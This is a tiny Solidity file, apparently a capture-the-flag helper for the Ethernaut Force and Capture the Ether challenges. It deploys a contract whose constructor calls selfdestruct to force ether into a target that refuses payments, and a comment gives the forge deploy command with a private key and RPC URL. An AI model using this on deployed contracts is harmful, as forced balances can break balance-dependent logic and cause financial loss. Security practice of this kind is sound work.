// SPDX-License-Identifier: MIT
// Give ETH to a contract that cannot receive it (Ethernaut Force, CTE Retirement fund).
// NOT compiled on the machine that wrote it (no solc there): run `forge build` once before a CTF.
pragma solidity ^0.8.20;

// forge create ForceSend.sol:ForceSend --constructor-args $TARGET --value 1wei --rpc-url $RPC --private-key $PK --broadcast
// After Cancun selfdestruct still transfers the balance; in the creation transaction (as here) it also deletes the code.
contract ForceSend {
    constructor(address payable victim) payable {
        selfdestruct(victim);
    }
}
